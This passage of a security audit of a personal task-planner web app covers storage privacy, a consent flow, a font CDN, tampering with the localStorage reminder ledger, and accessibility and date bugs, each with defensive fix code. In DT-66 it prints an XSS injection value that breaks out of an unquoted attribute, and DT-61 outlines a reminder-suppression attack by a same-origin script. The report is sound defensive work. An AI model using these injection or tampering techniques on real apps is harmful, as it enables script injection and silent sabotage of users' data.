**Description.** Four keys hold user content, all written as plain `JSON.stringify` through `LSset` (L170) with no encryption: `dt.tasks` (L214/215/243), `dt.cache` (L230), `dt.nosample` (L240/243) and `dt.fired.<date>` (L242/320). `dt.tasks` and `dt.cache` each hold the complete corpus — every title, every details body, times, categories and the full `done` date history. **In db mode the remote store is authoritative, yet L230 duplicates the entire freshly-received corpus into `localStorage` on every non-cache snapshot**, and the sole consumer is the cosmetic pre-boot paint at L220. `grep -n removeItem` returns exactly one hit (L315), which only touches `dt.fired.*`. There is no sign-out hook, no "clear local data" control and no export.

**Attack path.** Any same-origin script, a browser extension, or anyone with filesystem access to the browser profile.

**Impact.** The user's private calendar text persists in cleartext on disk indefinitely — including when they believed they were using the account-backed mode — with no way to remove it from inside the app.

**Correction.** No material correction; low is right (personal task list, local access or same-origin script required, and the data is in the account store anyway). One wording fix: the parenthetical "this app can deny storage to its neighbours" is speculative about the artifact origin's quota behaviour and should be phrased as a possibility, not a precondition.

**Remediation.** Stop mirroring the whole corpus when the remote store is authoritative (or cap and scope the mirror per DT-18), and add an explicit "clear local data" control plus an export.

```js
// cache only what the pre-boot paint needs, scoped to the user
if(!s.metadata.fromCache&&uid)LSset('dt.cache.'+uid,fresh.slice(0,50).map(t=>({id:t.id,title:t.title,time:t.time,cat:t.cat,date:t.date,repeat:t.repeat,done:t.done})));
// and a visible control:
function clearLocal(){Object.keys(localStorage).filter(k=>k.startsWith('dt.')).forEach(k=>localStorage.removeItem(k))}
```

**Rewrite note.** This splits: the `dt.cache` full-corpus mirror is **obviated** (it is not ported), while the retention/deletion/export obligation is genuinely **new risk** once the data lives in hosted Postgres. Add what the current app lacks entirely: a real account-deletion path that removes rows (not just the auth user), a data export, and a documented retention position. Keep the client-side mirror minimal and scoped (DT-18), enable encryption at rest, restrict `anon` key capability through RLS, and make sure sign-out clears every persisted cache **and** the service-worker caches.

**Merged from** (3 raw reports): privacy ×2, storage.

---

#### DT-58 — Per-task completion history is retained with no retention control and no deletion path short of deleting the task

| | |
|---|---|
| **Severity** | Low |
| **Category** | privacy |
| **CWE** | CWE-359: Exposure of Private Personal Information to an Unauthorized Actor |
| **Location** | `src/index.html:211` |
| **Status** | CONFIRMED |
| **Rewrite class** | NEW-RISK |

```js
const body=t=>({title:t.title,details:t.details,time:t.time,cat:t.cat,remind:t.remind,repeat:t.repeat,date:t.date,done:t.done.slice(-60),created:t.created});
```

**Description.** Every tick of a repeating task appends an ISO date string to `t.done` (L239) and persists it. There is no expiry, no age-based pruning and no user-facing control — `renderPanel()` (L290–297) renders Title/Time/Reminder/Repeats/Details and the toggle/edit/delete actions only. `norm()` preserves `done` on every read. The only removal path is `del()` (L257), which deletes the whole task. For a `daily` or `weekdays` task this accumulates a longitudinal behaviour log ("did they take their medication on 2026-11-14?") in a category set that includes `health`, replicated to both the remote store and cleartext local storage.

**Attack path.** None required; this is retention by default.

**Impact.** A behavioural record the user did not ask for and cannot manage, in categories where the inference is meaningful.

**Correction.** Tighten one phrase: "capped at 60 entries on write but otherwise retained indefinitely" reads as unbounded. It **is** bounded in count — 60 completions, a rolling ~60-day window for `daily` and ~12 weeks for `weekdays`. The sharper framing is the one the finding gestures at: **the bound exists by accident** (a `.slice(-60)` chosen for payload size) rather than by policy, so no one can rely on it and no one chose it.

**Remediation.** Make retention a deliberate choice: an explicit window with a stated default, a way to clear history without deleting the task, and inclusion in any export.

```js
// panel actions
<button class="btn" data-a="clearhist">Clear completion history</button>
// handler: t.done=[];persist(t);render()
```

**Rewrite note.** Normalising completions into `task_completions` (DT-34) **removes the accidental cap and therefore makes retention unbounded unless it is designed.** Set an explicit retention window enforced by a scheduled delete, plus a per-task "clear history" action, and include completions in both the export and the account-deletion cascade (`on delete cascade` from tasks and from the user) — that cascade is the strongest item here.

---

#### DT-59 — The menu-bar/tray permission is bundled into a prompt labelled only "Turn on pop-up reminders", and into a button labelled "Test pop-up"

| | |
|---|---|
| **Severity** | Low |
| **Category** | privacy |
| **CWE** | CWE-451: User Interface Misrepresentation of Critical Information |
| **Location** | `src/index.html:365` |
| **Status** | CONFIRMED |
| **Rewrite class** | NEW-RISK |

```js
async function askPerms(){try{applyPerms(await desk.permissions.request(['notifications','menu-bar']))}catch(e){flash('Couldn’t ask for notification permission right now.')}}
```

**Description.** Both capabilities are genuinely used, but the consent is not accurate. `askPerms()` requests `notifications` **and** `menu-bar` in one call, behind a button labelled only "Turn on pop-up reminders" (L370). Granting `menu-bar` sets `trayOK` (L364), the sole gate on L384–386, where up to six task titles are published continuously to the OS tray (DT-56) — which the label does not mention and for which **there is no off switch anywhere in the UI** (`trayOK` is assigned only at L364). Worse, the only unconditionally-rendered control is `<button … data-s="test">Test pop-up</button>` (L376) — a label promising a harmless preview — and L422 makes it a permission trigger: `if(desk&&desk.notification&&perm==='prompt')await askPerms()`.

**Attack path.** None required; this is the designed consent flow.

**Impact.** The user's task titles become ambiently visible in the OS chrome on the basis of consent they were not accurately asked for, triggered by a button that promised only to show them an example.

**Correction.** None.

**Remediation.** Request the two capabilities separately with accurate labels, state what the tray will display before requesting `menu-bar`, give the tray an off switch — and, cheaper and better, a **content** control, since the tray leaks titles and the count is already computed at L383.

```js
// L422 — the whole fix for the mislabelled trigger: notify() already renders the toast unconditionally
if(a==='test'){ /* no askPerms() */ const n=new Date(); notify({…}) }
// separate requests
await desk.permissions.request(['notifications']);            // "Turn on pop-up reminders"
await desk.permissions.request(['menu-bar']);                 // "Show today's tasks in the menu bar"
// tray content preference: titles | counts only | off
```

**Rewrite note.** The Electron permission pair disappears, but **browser notification permission is one-shot: a denied prompt is effectively permanent and cannot be re-asked.** Never call `Notification.requestPermission()` on page load or behind a mislabelled control — gate it on an explicit "Enable reminders" action, explain beforehand what will be shown and where, and keep a separate, revocable setting for the push subscription so turning reminders off does not require revoking a browser permission the user cannot easily restore.

**Merged from** (2 raw reports): privacy ×2.

---

#### DT-60 — The third-party font CDN is a render-blocking dependency that discloses IP, User-Agent, Accept-Language and app-open timing on every load

| | |
|---|---|
| **Severity** | Low |
| **Category** | privacy |
| **CWE** | CWE-1104: Use of Unmaintained Third Party Components |
| **Location** | `src/index.html:9` |
| **Status** | CONFIRMED |
| **Rewrite class** | OBVIATED |

```html
<link rel="preconnect" href="https://fonts.googleapis.com"><link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
```

**Description.** Lines 9–10 are the only outbound network egress the page itself initiates — `grep` finds no `fetch(`, `XMLHttpRequest`, `sendBeacon`, `WebSocket` or `serviceWorker` anywhere in the file. Neither link carries `referrerpolicy` and there is no `<meta name="referrer">`; modern browsers default to `strict-origin-when-cross-origin`, so the full URL does not leak but the **deployment origin does**, along with IP, UA and Accept-Language, on every load. The `preconnect` hints open the connections eagerly. Separately, a `<link rel="stylesheet">` in `<head>` is render-blocking: the app is otherwise fully local, so on a bad network or behind a CDN block the user waits for the browser's connection timeout before seeing a task list that needed no network at all. (The body font stack at L21 does list `system-ui,sans-serif` fallbacks, so the page is legible once it paints.)

**Attack path.** Passive observation by the CDN operator; no active attack.

**Impact.** Third-party visibility into when and how often an identifiable individual opens their personal day planner, and from which network, for a purely cosmetic dependency — plus availability loss on an app whose value proposition is working offline-first. **No task content leaves the device by this route.**

**Correction.** One inaccuracy: "the application's only outbound network egress" is true of the file's own code but not of the running app — in the Artifacts runtime `window.claude.use('db')` (L217, L223) and `col.onSnapshot` (L227) perform network I/O through the host, carrying task content. The font CDN is the only egress *the page itself* initiates, and the only one in a plain static deployment.

**Remediation.** Self-host the two font families. If the CDN is kept, add `referrerpolicy="no-referrer"` and load it non-blockingly with the system-font fallback.

**Rewrite note.** **Already done and verified** — `app/layout.tsx` imports `Inter, Space_Grotesk` from `next/font/google`, which fetches and self-hosts the font files at build time, inlines the `@font-face` CSS and emits zero runtime requests to Google. The egress, the referrer question and the render-blocking link all disappear together (same fix as DT-38). Set `display: 'swap'` and a local fallback so first paint never waits on a font.

**Merged from** (3 raw reports): privacy ×2, dos.

---

#### DT-61 — The `dt.fired` ledger is unauthenticated, unvalidated suppression state, so pre-seeding it silently disables chosen reminders

| | |
|---|---|
| **Severity** | Low |
| **Category** | storage |
| **CWE** | CWE-602: Client-Side Enforcement of Server-Side Security |
| **Location** | `src/index.html:320` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
if(nm>=at&&nm-at<=15&&!fired.has(k)){fired.add(k);LSset('dt.fired.'+today,[...fired]);notify(t)}
```

**Description.** The entire reminder-delivery decision is gated on a de-duplication Set seeded verbatim from `localStorage` (L312) with no integrity protection and no validation. The key format at L319 is fully deterministic — `` `${t.id}|${t.time}|${t.remind}` `` — and **every component is readable from the same `localStorage`**, since `dt.cache`/`dt.tasks` hold the full corpus in cleartext (DT-57). So any same-origin script can compute the exact keys for the victim's tasks and write them into `dt.fired.<today>` in advance; those reminders then never fire — no toast, no chime, no OS notification — while the UI continues to show the bell icon (L280) and the "Reminder set for …" confirmation (L256).

**Attack path.** Any same-origin script (co-resident artifact, browser extension content script) reads `dt.cache` for ids/times/leads, computes the keys, and writes them to `dt.fired.<today>`.

**Impact.** Targeted, silent denial of the app's core function for a day at a time, selectable per task. Low absolute severity for a personal planner, but silent and unnoticeable.

**Correction.** Two bounds. Suppression is **day-scoped and self-clearing** — L315 resets `fired` and deletes stale `dt.fired.*` keys at the local-midnight rollover (subject to DT-62) — so the attacker must rewrite daily. And the capability ordering matters: anyone who can write that key can equally read `dt.cache` or rewrite the task list outright, so silent suppression is the **subtlest, not the strongest** thing they can do. The original CWE-565 is cookie-specific; CWE-602 fits localStorage better.

**Remediation.** **v1 has no real defence** — all the state the client could reconcile against lives in the same writable store, and a well-formed attacker-written array passes any shape check. The only honest v1 action is to surface a reminder that was suppressed without having been shown.

```js
// record why a reminder was skipped, and show it
if(fired.has(k)&&!shownThisSession.has(k))missed.push(t);
// after the loop: if(missed.length)flash(`${missed.length} reminders were already marked delivered`);
```

**Rewrite note.** "Delivery state lives in client storage where anything on the origin can edit it" ports to any client-side scheduler. **This is the actual fix:** move the ledger server-side — `reminder_deliveries` rows written by the sending job and protected by RLS, so the client can read its own delivery history but cannot fabricate a suppression. The client cache then becomes advisory and a tampered copy cannot stop a push from being sent.

**Merged from** (2 raw reports): storage ×2.

---

#### DT-62 — The `dt.fired` cleanup is unreachable under normal use, and when it does run it enumerates and deletes by an unowned prefix

| | |
|---|---|
| **Severity** | Low |
| **Category** | storage |
| **CWE** | CWE-459: Incomplete Cleanup |
| **Location** | `src/index.html:315` |
| **Status** | CONFIRMED |
| **Rewrite class** | OBVIATED |

```js
if(today!==firedDay){firedDay=today;fired=new Set();try{Object.keys(localStorage).filter(k=>k.startsWith('dt.fired.')&&k!=='dt.fired.'+today).forEach(k=>localStorage.removeItem(k))}catch(e){}}
```

**Description.** Two defects in one line.

1. The only garbage collection of per-day ledgers is gated on `today!==firedDay`, but `firedDay` is initialised at L312 to `ymd(new Date())` **on every script load** — so on the normal pattern (open the app, use it, close it, open it the next day) the condition is never true and the branch never runs. **It is reachable only if the tab stays open across midnight.**
2. When it does run it calls `Object.keys(localStorage)` — the whole origin's key set, not a namespaced view — and deletes by the prefix `dt.fired.`, which carries no app identifier, no version and no random namespace component.

**Attack path.** The accumulation needs no attacker; the collateral-deletion case needs a neighbouring same-origin app using the exact literal prefix `dt.fired.`.

**Impact.** Untidy persistence plus a retained usage log; and, in the shared-origin case, deletion of a neighbouring app's data.

**Correction.** Two over-statements trimmed. (1) "One stale key per day of use" — a `dt.fired.<ymd>` key is created only when a reminder actually fires (L320) or via `keepSample` (L242), so accumulation is one key per day **on which a reminder fired**, each holding a short array of `id|time|remind` strings. The storage-budget impact is negligible; frame it as untidy persistence and a retained usage log, **not** as quota pressure compounding DT-06. (2) `dt.fired.` is more specific than "a two-letter abbreviation" implies, so the collision case is a namespacing-hygiene point rather than a plausible collateral-deletion scenario. The reachability defect is the substantive half and is sound.

**Remediation.** Sweep on boot as well as on rollover, and namespace the keys.

```js
const NS='dailytasks.v1.';
function sweepFired(today){try{Object.keys(localStorage)
  .filter(k=>k.startsWith(NS+'fired.')&&k!==NS+'fired.'+today)
  .forEach(k=>localStorage.removeItem(k))}catch(e){}}
sweepFired(ymd(new Date()));     // at boot, not only on an in-session rollover
```

**Rewrite note.** The `localStorage` ledger disappears once delivery state lives in Postgres (DT-61) and the app is served from its own origin rather than a shared artifact origin. Carry forward only the habit: prefix any remaining browser-storage key with an app- and version-specific namespace, and **never delete by a generic prefix scan.**

**Merged from** (3 raw reports): storage ×3.

---

### INFO

---

#### DT-63 — The new-task form lives in a complementary landmark named "Task details" and has no accessible name of its own

| | |
|---|---|
| **Severity** | Info |
| **Category** | a11y |
| **WCAG** | 1.3.1 (A), 2.4.6 (AA) |
| **Location** | `src/index.html:141` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```html
<aside id="panel" aria-label="Task details"></aside>
```

**Description.** `<aside>` maps to `role="complementary"` — content tangential to the main content — yet this element is the app's only editing surface and, below 860px, its modal (DT-03). Its `aria-label` is a hardcoded string set once in the static markup and never touched: `renderPanel()` (L290) and `showForm()` (L300) only assign `innerHTML`. So landmark navigation announces "Task details" for the empty state, a selected task, the new-task form and the edit form alike. The form (L300) carries `id="form" novalidate` and nothing else — no `aria-label`, no heading — and the create-vs-edit distinction is carried solely by `<span class="lbl">${e.id?'Edit task':'New task'}</span>`, a styled span with no semantics.

**Attack path.** None required.

**Impact.** Landmark navigation mislabels and under-weights the app's primary editing surface. Note `renderPanel()` *does* emit an `<h2>` for a selected task and for the empty state — **the form is the one panel state with no heading at all**, which is the state where the mode distinction matters most.

**Correction.** None.

**Remediation.** Derive the panel's name from the current mode rather than hardcoding one string, and give the form its own heading — which satisfies both this and DT-03's `aria-labelledby` requirement with one change.

```js
$('#panel').setAttribute('aria-label', editing ? (editing.id?'Edit task':'New task') : (sel?'Task details':'No task selected'));
// showForm(): <h2 id="form-title">${e.id?'Edit task':'New task'}</h2>  (replacing the <span class="lbl">)
```

**Rewrite note.** Landmark choice is a markup decision that ports verbatim. In the rewrite the panel should be a Dialog below 860px (DT-03) with `aria-labelledby` pointing at its own heading, and a named region above it.

---

#### DT-64 — Escape discards an in-progress task form without warning and without restoring focus

| | |
|---|---|
| **Severity** | Info |
| **Category** | a11y |
| **WCAG** | 3.3.4 (AA), 2.4.3 (A) |
| **Location** | `src/index.html:425` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
document.addEventListener('keydown',e=>{if(e.key==='Escape'){if(editing){editing=null;renderPanel()}closeSheet()}});
```

**Description.** The document-level Escape handler is unconditional on focus location, with no dirty check and no confirmation. `editing` holds the values captured when the form *opened*, but the live field values are only in the DOM, which `renderPanel()` destroys via `p.innerHTML=` on the next line — nothing reads `$('#form').elements` first, so everything typed into title, details, time, date, reminder, repeat and category is gone. Focus is not restored: the opener may be `#add` (L393) or a `.task` row, and neither is recorded. `Cancel` (L412) and `close` (L405) behave identically.

**Attack path.** None required.

**Impact.** Unrecoverable loss of user-entered data from one accidental keypress, plus silent focus loss. Rated info because the data at stake is a single unsaved form.

**Correction.** None.

**Remediation.** Note two things about this codebase: the handler is document-level, so a dirty check must also decide what happens when focus is *outside* the form (today it closes regardless, which is the more surprising case); and `editing` is a snapshot taken at open time and **cannot serve as a draft** — a draft fix must read the form elements before the `innerHTML` swap.

```js
const formDirty=()=>{const f=$('#form');if(!f)return false;
  return f.t_title.value.trim()!==(editing.title||'')||f.t_details.value.trim()!==(editing.details||'')/* … */};
document.addEventListener('keydown',e=>{if(e.key!=='Escape')return;
  if(editing&&formDirty()&&!confirm('Discard this task?'))return;
  if(editing){editing=null;renderPanel();if(lastTrigger)lastTrigger.focus()}closeSheet()});
```

**Rewrite note.** Dialog primitives close on Escape by default, so this reappears for free. Intercept `onOpenChange`/`onEscapeKeyDown` when the form is dirty (`formState.isDirty`) and confirm; persist a draft to the mutation cache or sessionStorage so an accidental dismissal is recoverable. Focus return comes free from the Dialog primitive.

---

#### DT-65 — Clock-boundary edge cases: the open view silently becomes "Yesterday" at midnight, and `openNew()` proposes a past time after 23:30

| | |
|---|---|
| **Severity** | Info |
| **Category** | correctness |
| **CWE** | CWE-682: Incorrect Calculation |
| **Location** | `src/index.html:245` |
| **Status** | DISPUTED |
| **Rewrite class** | CARRIES |

```js
let m=Math.ceil((nowMin()+1)/30)*30;if(m>=1440)m=1410;
```

**Description.** Two small defects in the same date layer.

1. `tick()` correctly rolls `firedDay` and the reminder scan to the new day (L315, L317), but **`view` is never touched** — so at the minute boundary L324 fires a render, `diff` becomes -1, and the header relabels itself "Yesterday" while still listing yesterday's tasks, even though reminders are now firing for today.
2. `openNew()` intends "the next half-hour slot" and clamps the midnight overflow back to 1410 (23:30), which is in the past for every minute from 23:31 onwards. With the default `remind:10` (L246) that gives `at=1400`.

**Attack path.** None required.

**Impact.** The header and the list describe a different day from the one reminders fire for; and a task added late at night defaults to a past time.

**Correction.** Part 2 was **mis-stated and is corrected**. Between **23:31 and 23:35** the proposed 23:30 slot is in the past and the reminder **fires instantly**, because `save()` calls `tick()` (L256) and the already-elapsed catch-up window at L319–320 still matches (`nm-at<=15`). Only from **23:36 to 23:59** is the confirmed reminder never delivered — not "from 23:35" as originally written. Part 1 also has an escape hatch worth noting: L269 re-enables `#today` once `diff` goes to -1, so the user can get back with one click.

**Remediation.**

```js
// 1 — follow the clock when view was the previous "today"
if(today!==lastToday){ if(view===lastToday)view=today; lastToday=today; }
// 2 — roll to the next day instead of clamping backwards
let m=Math.ceil((nowMin()+1)/30)*30, date=view;
if(m>=1440){m=0;date=addDays(view,1)}      // openNew() currently hardcodes date:view
editing={id:null,…,time:`${pad(Math.floor(m/60))}:${pad(m%60)}`,date};
```

**Rewrite note.** Both are date-arithmetic bugs in logic that ports. Fold them into the date-helper unit tests alongside DT-08 and DT-45: "day rollover while the app is open", "default time proposed at 23:31–23:35" (instant fire) and "default time proposed at 23:36–23:59" (never fires) — they are different branches and need separate tests. With a `useNow()` hook driving the clock (DT-01) the rollover case becomes easy to handle explicitly rather than accidentally.

**Merged from** (2 raw reports): correctness ×2.

---

#### DT-66 — `esc()` omits the backtick and `=` — safe only because every attribute in the file is double-quoted

| | |
|---|---|
| **Severity** | Info |
| **Category** | dom-xss |
| **CWE** | CWE-79: Improper Neutralization of Input During Web Page Generation |
| **Location** | `src/index.html:168` |
| **Status** | DISPUTED |
| **Rewrite class** | OBVIATED |

```js
const esc=s=>String(s??'').replace(/[&<>"']/g,c=>({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]));
```

**Description.** The escaper neutralises `& < > " '` and nothing else. The "every attribute is double-quoted" premise holds under inspection: L280 `data-id="…"`, `title="…"`, `aria-pressed="…"`, `aria-label="…"`; L301/L303 `value="…"`; L299/L305 `value="${k}"`; L175 `width="${w}"`. L284 uses `CSS.escape` for its selector. So the escaper is adequate for text nodes and double-quoted attributes **as used**. Recorded because this contract is load-bearing for every other escaping judgement in this report, and it is incidental rather than documented.

**Attack path.** Not reachable today; requires a future unquoted attribute.

**Impact.** None currently.

**Correction.** The omission list is **incomplete in the way that matters**. For an unquoted attribute value the breaking characters are whitespace first and foremost (space, tab, LF, FF, CR), then `"`, `'`, `<`, `>`, `` ` `` and `=`. `esc()` already covers the quotes and angle brackets, so the single most exploitable gap in an unquoted context is **the space**: `<div class=${esc(x)}>` with `x = "a onclick=alert(1)"` injects regardless of whether `=` is escaped. Restate the contract: **`esc()` is safe for text nodes and quoted attribute values only; unquoted attribute values are unsafe and cannot be made safe by this function.**

**Remediation.** The original's first option — "add backtick and `=` to the character class" — is **wrong and withdrawn**: it does not make the escaper safe for unquoted attributes, because whitespace still terminates the value, and it would create exactly the false confidence the finding set out to prevent. Document the contract instead.

```js
// esc(): safe for TEXT NODES and DOUBLE-QUOTED ATTRIBUTE VALUES only.
// Never interpolate into an unquoted attribute — whitespace alone breaks out.
const esc=s=>String(s??'').replace(/[&<>"']/g,c=>({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]));
```

**Rewrite note.** JSX escaping replaces this entirely and has no equivalent gap, since React never interpolates into raw attribute syntax. The only way to reintroduce it is `dangerouslySetInnerHTML` or manual HTML string building — ban both via `react/no-danger` as an eslint error (same control as DT-48).

---

## 6. Investigated and ruled out

This section exists so you know what *not* to worry about, and so nothing here gets re-litigated during the rebuild.

### 6.1 Refuted after verification

| ID | Claim | Why it does not stand |
|---|---|---|
| DT-37 | "No automated verification: `tests/` and `.github/workflows` are empty, and nothing in the app is exported so the pure logic cannot be tested at all" | **The quoted evidence is not in the file.** `package.json` L15 is `"test": "vitest run"` — there is no `node --test --experimental-strip-types` script anywhere in it, and the package is already `"version": "2.0.0"` with a Next.js + Supabase description, `next`/`react`/`@supabase`/`zod` dependencies and vitest. `tests/` is **not** empty: it holds `date.test.ts` and `task.test.ts`, which import real modules (`../lib/domain/date`, `../lib/domain/task`) and exercise exactly the date/repeat/reminder logic the finding says cannot be tested — including an 80,000-day `addDays`/`diffDays` round-trip and leap-year cases. The `.gitignore` line cited is off by one. The `src/index.html` structural claims are individually true (L161 `<script>` with no `type=module`, L162 `{`, L429 `}`, no export or global assignment) but the conclusion drawn from them — that the product's logic cannot be tested and that remediation is not durable — is contradicted by the `lib/` + `tests/` that already exist alongside it. **The only surviving part is that `.github/workflows/` is genuinely empty**, which is noted in §7.3 rather than kept as a finding. |

### 6.2 Dropped in triage

| Raw finding | Why dropped |
|---|---|
| ops — "No linter, formatter, lockfile or HTML validation" | **Contradicted by the current repo.** The finding asserts "no `package-lock.json` … verified by listing the root", but `package-lock.json` exists (lockfileVersion 3), and `package.json` has already been migrated to v2.0.0 with `"lint": "next lint"` and `"typecheck": "tsc --noEmit"`. Its evidence quote (`"scan": "node scripts/scan.mjs"`, `"test": "node --test tests/"`) is not in `package.json` — it is in `docs/package.v1.json`, the archived v1 manifest. |
| correctness — "Tray icon is drawn as opaque black only, regenerated via `toDataURL` on every sync" | The finding itself concedes the `roundRect` feature detect is correct and that no attacker input reaches `icon()`. What remains is a cosmetic contrast nit on a surface (Electron tray) the rewrite removes entirely, plus a canvas re-encode already rate-limited by the `sig===lastSig` early return at L382. Design choice, no attacker, no carried impact. |
| ops — "Maintainability: 38 KB single file with 762-character lines … and no README" | Accurate but **entirely obviated**: the rewrite replaces the single file with a TypeScript module tree, so none of the measured properties survive. The one durable consequence (nothing is enforced) is recorded in §7.3. |
| supply-chain — "Prior scan's missing-SRI findings are not actionable" | A meta-finding about `docs/scan-results.json`, not a defect in the target. Its substance — the CSS2 endpoint varies by User-Agent, so a pinned `integrity` hash would break the page for some browsers — is preserved as a remediation caveat **inside DT-38**. |

Additionally, **56 raw reports were absorbed as duplicates** into the 65 findings above; each finding records its merge count and the specialists that reported it.

### 6.3 Whole classes deliberately not reported

Confirmed absent by grep against `src/index.html`:

| Class | Why there is nothing to report |
|---|---|
| Server-side vulnerabilities | There is no server. `scripts/serve.mjs` is a localhost dev server, not a deployment. |
| SQL injection | No SQL anywhere. |
| HTTP client issues (SSRF, TLS, header handling) | No `fetch`, `XMLHttpRequest`, `sendBeacon` or `WebSocket` in the file. |
| Cookie security | No cookie is set or read. |
| `postMessage` / cross-frame messaging | No `postMessage` listener or sender. |
| URL / query-string parsing | No `location.search`, `URLSearchParams` or hash routing. |
| Dependency vulnerabilities | The shipped page has **no JavaScript dependencies at all** — one `<link>` to a font CDN is the entire third-party surface (DT-38, DT-60). |
| `scripts/scan.mjs` and `scripts/serve.mjs` | Out of scope except where they bear on what the shipped page actually receives — which is DT-35 (the CSP exists only in the dev server). |

---

## 7. Non-security findings

The same defects, re-cut by what they actually cost you. Severity and ids are unchanged; this is a different index into §5.

### 7.1 Correctness

The reminder engine is where the real damage is, and it is concentrated in one design decision: **delivery state is keyed on mutable content and reasoned about in minutes-of-day rather than absolute instants.**

- **Reminders that never arrive.** A lead that crosses midnight by more than 15 minutes never fires (DT-08). Anything missed while the tab was closed is dropped with no record and no retry (DT-08). Snoozing destroys the reminder it was meant to defer, because the suppression is persisted and the deferral is not (DT-27). More than three reminders due in the same tick silently discards the extras, already marked delivered (DT-24). A `NaN` `remind` from a crafted record permanently disables a task's reminder while the UI shows nothing wrong (DT-39).
- **Reminders that arrive wrongly.** Editing a task's time or reminder re-fires an already-delivered one (DT-28). The sample day fires real OS notifications for seven tasks the user never created (DT-46). A task added between 23:31 and 23:35 fires its reminder instantly (DT-65).
- **Writes that do not land, reported as success.** "Saved." for a `localStorage` write that threw (DT-06); "Task deleted." for a delete that never reached the account (DT-07); "Saved." for an edit to a task that no longer exists, and for a write later rejected with no rollback (DT-30).
- **Data quietly destroyed.** Completion history truncated at 60 *insertions*, out of date order, so past days change their answer (DT-34). Whole-document `set()` erasing any field a newer build wrote, last-write-wins across devices (DT-32). `norm()`'s silent coercions written back to the authoritative store by a checkbox click (DT-31). A corrupt local store indistinguishable from a first run, overwritten by the next save (DT-26). A transient outage blanking the rendered day (DT-09).
- **Date arithmetic.** Two-digit years mapped to 19xx, stranding a task on an unreachable day (DT-45). A weekday-repeating task saved with a weekend start lands on an empty day (DT-29). The open view silently becomes "Yesterday" at midnight while reminders fire for today (DT-65). Mon–Fri hardcoded as a modulo trick, `en-GB` hardcoded for dates, and a 12-hour clock in the list against a locale-rendered `<input type="time">` in the editor — the same task shown as `3:30 pm` and `15:30` (DT-52).

### 7.2 Accessibility

**This is the largest block in the report — 19 raw reports, 16 findings after merging — and the one category a framework migration does nothing for on its own.** Five are blocking failures on the app's only editing surface.

| What fails | Findings |
|---|---|
| **Focus management** — destroyed on every selection and once a minute; dropped by the Today button; dropped by the delete confirm; relocated by a stale flag; lost on Escape | DT-01, DT-04, DT-12, DT-17, DT-64 |
| **Roles and semantics** — a modal with no dialog role, trap, return or inert background; a focusable `<li>` acting as a button; a list stripped of its role in WebKit; a form inside a "complementary" landmark with no name or heading; non-heading section labels | DT-03, DT-10, DT-42, DT-44, DT-63 |
| **Names and labels** — two free-text fields with no programmatic label; a label mutated by DOM surgery with no announcement; icon-only metadata carried by `title` on a generic span | DT-02, DT-13, DT-43 |
| **Status and errors** — nothing announced on navigation or mode change, so "Saved in this browser only" is sighted-only; a validation error signalled by swapping a placeholder, focused *before* the text changes; one assertive region holding interactive controls | DT-11, DT-16, DT-15 |
| **Perceivability** — field borders at 1.08–1.25:1 against their surface; a focus ring in the same colour as the toast it is drawn on | DT-14, DT-05 |

Rebuild instruction, in one line: **adopt headless dialog and field primitives, and make `jsx-a11y` a required CI check** — that alone closes DT-02, DT-03, DT-04, DT-10, DT-16 and DT-64.

### 7.3 Release readiness

- **Nothing out-of-tab works.** No service worker, no manifest, no use of the standard `Notification` API — reminders exist only while the tab is open, and a plain static deployment is told to "Open in the Claude desktop app", which it cannot do (DT-36, DT-55).
- **No runtime containment.** No CSP on the shipped page; the only policy in the repo is a localhost dev-server header, and its `strict` profile is unreachable by design (seven `innerHTML` assignments plus one inline style attribute) (DT-35). A static deployment is also framable, because `frame-ancestors` cannot be set from HTML (DT-51).
- **No recovery path.** A single poisoned `localStorage` value throws at module scope and the page is dead for the rest of the day, with no `window.onerror`, no error state and no in-app way to clear storage (DT-21). A stalled host capability leaves the app permanently read-only with reminders off, behind a plausible "still loading" message (DT-25).
- **No user data controls.** No export, no delete-all, no retention position, and nothing that ever clears the cleartext corpus from disk (DT-57, DT-58).
- **CI is empty.** `.github/workflows/` contains nothing — the one surviving fragment of the refuted DT-37. The repo *does* already have `vitest`, real tests in `tests/`, `next lint` and `tsc --noEmit` wired in `package.json`; **none of it is enforced by anything.** Making `lint`, `typecheck` and `test` required checks is the cheapest durable control in this report, and it is what makes the a11y and date-arithmetic rebuild requirements stick.

---

## 8. Residual risk and limits of this assessment

Read this before treating any status in §5 as settled.

**No executed proof-of-concept — anywhere.** The planned jsdom exploit-validation stage did not run; the assessment hit a usage limit before it executed. "CONFIRMED" in this report means *the cited lines were verified in the file and the causal chain was traced by reading the code*. It does not mean a failure was observed. The findings most exposed by this gap are the ones whose mechanism depends on runtime behaviour rather than on source: DT-21 (does a module-scope throw really leave the page in the L139 placeholder state?), DT-40 (does the array-typed `time` really match no group?), DT-41 (is the TypeError really thrown before assignment?), DT-48 (does `hm()` really pass `s.slice(3)` through into `innerHTML`?). Each is a short jsdom test. Run them.

**No live instance was tested.** No deployed URL, no Artifacts-hosted copy, no Electron host. Everything about host behaviour is inferred from how the page uses the capability, not from observing the capability.

**No host-rule review.** The Artifacts `db` security rules are the actual tenant-isolation control behind L225 and they are **not in scope and cannot be read from here**. DT-19 is therefore filed as hygiene, not as an authorization defect — but that classification rests on an assumption about rules nobody on this assessment has seen.

**No dependency scan — because there is nothing to scan.** The shipped page has no JavaScript dependencies. This changes completely in the rewrite: `next`, `react`, `@supabase/supabase-js`, `zod`, `web-push` and their transitive trees all become in-scope, and a lockfile-based scan becomes necessary for the first time.

**No browser-matrix testing.** Several findings are engine-specific and were reasoned from documented behaviour rather than observed: DT-42 (WebKit's list-role mapping), DT-17 (whether clicking a `<button>` focuses it — Chromium and Gecko yes, WebKit no), DT-44 (whether blockified flex children are separated in accessible-name computation), DT-36 (Chrome's intensive tab throttling), DT-02 (HTML-AAM placeholder fallback). A real screen-reader pass and a browser matrix should replace these.

**Confidence is not uniform.** DT-14 (contrast arithmetic), DT-19 (host-rule assumption), DT-38 (CDN threat model), DT-48 (reachability), DT-51 (clickjacking geometry), DT-53 (Electron mnemonic behaviour) and DT-58 (retention inference) are the medium-confidence items. They are marked as such where the uncertainty lies, not hidden in a blanket disclaimer.

